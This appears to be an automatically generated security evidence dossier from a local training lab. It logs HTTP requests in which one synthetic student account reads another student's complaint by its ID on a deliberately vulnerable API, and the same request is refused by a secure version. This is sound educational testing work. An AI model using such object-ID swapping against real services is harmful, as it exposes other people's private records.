# Evidence Dossier: CD-LAB-01 — Broken Object Level Authorization (BOLA/IDOR)

**Generated:** 2026-11-30T14:39:26.870Z  
**Target Environment:** Local Controlled Workstation (`127.0.0.1`)  
**Data Classification:** Synthetic Educational Fixtures Only (`@campus.edu`)  

---

## 1. Executive Assessment Summary

- **Vulnerability ID:** `CD-LAB-01`
- **Assessment Status:** Confirmed Genuine & Exploitable in Lab; Prevented in Secure Mode
- **Raw Traffic Log:** [`raw-traffic.json`](./raw-traffic.json)

---

## 2. HTTP Request and Response Traffic Log

### Step 1: 1. Authenticate Student 2 in Lab

- **Timestamp:** `2026-11-30T14:39:26.410Z`
- **Target:** `LAB`
- **Endpoint:** `POST /lab/api/auth/login`
- **Status Code:** `200`

#### Request Headers & Body
```http
POST /lab/api/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "student2@campus.edu",
  "password": "[REDACTED]"
}
```

#### Response Headers & Body
```http
HTTP/1.1 200
access-control-allow-credentials: true
access-control-allow-headers: Content-Type, Authorization, X-Requested-With
access-control-allow-methods: GET, POST, PUT, PATCH, DELETE, OPTIONS
access-control-allow-origin: http://127.0.0.1:4001
connection: keep-alive
content-length: 259
content-type: application/json; charset=utf-8
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"103-rVblv8HJUDBFKnOMU/VAWl0+r/0"
keep-alive: timeout=5
set-cookie: campusdesk_lab_session=30be2aab8971de326a6b550a0105810026789c33739e2d48db7f5ce1de31bd60[REDACTED]; Path=/; HttpOnly; SameSite=Lax
x-powered-by: Express

{
  "success": true,
  "message": "Logged in to CampusDesk Vulnerability Lab.",
  "user": {
    "id": "c1f7b0e1-7c9b-4b2a-8801-000000000002",
    "email": "student2@campus.edu",
    "displayName": "Student Two (CSE)",
    "role": "student",
    "departmentId": "a1b2c3d4-1111-4111-8111-000000000001"
  }
}
```

**Observation:**  
> Student 2 successfully authenticated with campusdesk_lab_session cookie issued.

---

### Step 2: 2. Student 2 fetches Student 1 complaint (BOLA probe) in Lab

- **Timestamp:** `2026-11-30T14:39:26.414Z`
- **Target:** `LAB`
- **Endpoint:** `GET /lab/api/complaints/11111111-1111-4111-8111-000000000001`
- **Status Code:** `200`

#### Request Headers & Body
```http
GET /lab/api/complaints/11111111-1111-4111-8111-000000000001 HTTP/1.1
Cookie: campusdesk_lab_session=[REDACTED]


```

#### Response Headers & Body
```http
HTTP/1.1 200
access-control-allow-credentials: true
access-control-allow-headers: Content-Type, Authorization, X-Requested-With
access-control-allow-methods: GET, POST, PUT, PATCH, DELETE, OPTIONS
access-control-allow-origin: http://127.0.0.1:4001
connection: keep-alive
content-length: 1058
content-type: application/json; charset=utf-8
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"422-cs7SWoiUk1BARV83ei2OjlE2dx4"
keep-alive: timeout=5
x-powered-by: Express

{
  "success": true,
  "vulnerability": "CD-LAB-01: BOLA/IDOR - Complaint returned regardless of ownership or role",
  "authenticatedUser": {
    "id": "c1f7b0e1-7c9b-4b2a-8801-000000000002",
    "email": "student2@campus.edu",
    "displayName": "Student Two (CSE)",
    "role": "student",
    "departmentId": "a1b2c3d4-1111-4111-8111-000000000001"
  },
  "complaint": {
    "id": "11111111-1111-4111-8111-000000000001",
    "ticket_ref": "LAB-2026-0001",
    "created_by": "c1f7b0e1-7c9b-4b2a-8801-000000000001",
    "department_id": "a1b2c3d4-1111-4111-8111-000000000001",
    "category_id": "b1b2c3d4-2222-4222-8222-000000000002",
    "assigned_to": null,
    "subject": "Lab A Workstation Memory Fault",
    "description": "Workstation A-14 in Linux Laboratory experiences reproducible memory faults during practical tests.",
    "priority": "high",
    "status": "submitted",
    "resolved_at": null,
    "created_at": "2026-11-30T14:39:26.300Z",
    "updated_at": "2026-11-30T14:39:26.300Z",
    "department_name": "Computer Science and Engineering",
    "department_code": "CSE",
    "category_name": "IT Support & Labs",
    "creator_name": "Student One (CSE)",
    "creator_email": "student1@campus.edu"
  }
}
```

**Observation:**  
> VULNERABILITY CONFIRMED: Student 2 obtained full complaint details owned by Student 1 (subject: "Lab A Workstation Memory Fault", description: "Workstation A-14 in Linux Laboratory experiences reproducible memory faults during practical tests."). No authorization check against created_by.

---

### Step 3: 3. Student 2 fetches Student 1 complaint against Secure API

- **Timestamp:** `2026-11-30T14:39:26.449Z`
- **Target:** `SECURE`
- **Endpoint:** `GET /api/complaints/11111111-1111-4111-8111-000000000001`
- **Status Code:** `404`

#### Request Headers & Body
```http
GET /api/complaints/11111111-1111-4111-8111-000000000001 HTTP/1.1
Cookie: campusdesk_session=[REDACTED]


```

#### Response Headers & Body
```http
HTTP/1.1 404
connection: keep-alive
content-length: 178
content-security-policy: default-src 'self';base-uri 'self';font-src 'self';form-action 'self';frame-ancestors 'none';img-src 'self' data:;object-src 'none';script-src 'self';script-src-attr 'none';style-src 'self' 'unsafe-inline';upgrade-insecure-requests;connect-src 'self'
content-type: application/json; charset=utf-8
cross-origin-opener-policy: same-origin
cross-origin-resource-policy: same-origin
date: Mon, 30 Nov 2026 14:39:26 GMT
etag: W/"b2-s7NFMJpZXObkxdylHJSCsCuK1lo"
keep-alive: timeout=5
origin-agent-cluster: ?1
referrer-policy: strict-origin-when-cross-origin
vary: Origin
x-content-type-options: nosniff
x-dns-prefetch-control: off
x-download-options: noopen
x-frame-options: DENY
x-permitted-cross-domain-policies: none
x-request-id: 6619363a-0eae-49ea-b3d9-1132ef723ee3
x-xss-protection: 0

{
  "success": false,
  "error": {
    "code": "NOT_FOUND",
    "message": "Complaint not found."
  },
  "meta": {
    "requestId": "6619363a-0eae-49ea-b3d9-1132ef723ee3",
    "timestamp": "2026-11-30T14:39:26.448Z"
  }
}
```

**Observation:**  
> SECURE BEHAVIOR CONFIRMED: Secure API returned 404 NOT_FOUND. Ownership check WHERE created_by = ? enforced at database query level.

---


## 3. Comparative Security Analysis

| Evaluation Metric | Vulnerable Lab Mode (`:4001`) | Secure Production Mode (`:4000`) |
| :--- | :--- | :--- |
| **Authentication Enforcement** | Present (session cookie) | Present (session cookie + CSRF) |
| **Access Control Mechanism** | None / Defective | Strict Server-Authoritative Policy |
| **Observed Security Behavior** | Vulnerability reproduced | Secure rejection (404/403/429/Encoded) |
| **Data Integrity / Confidentiality** | Boundary violated | Integrity & Confidentiality preserved |
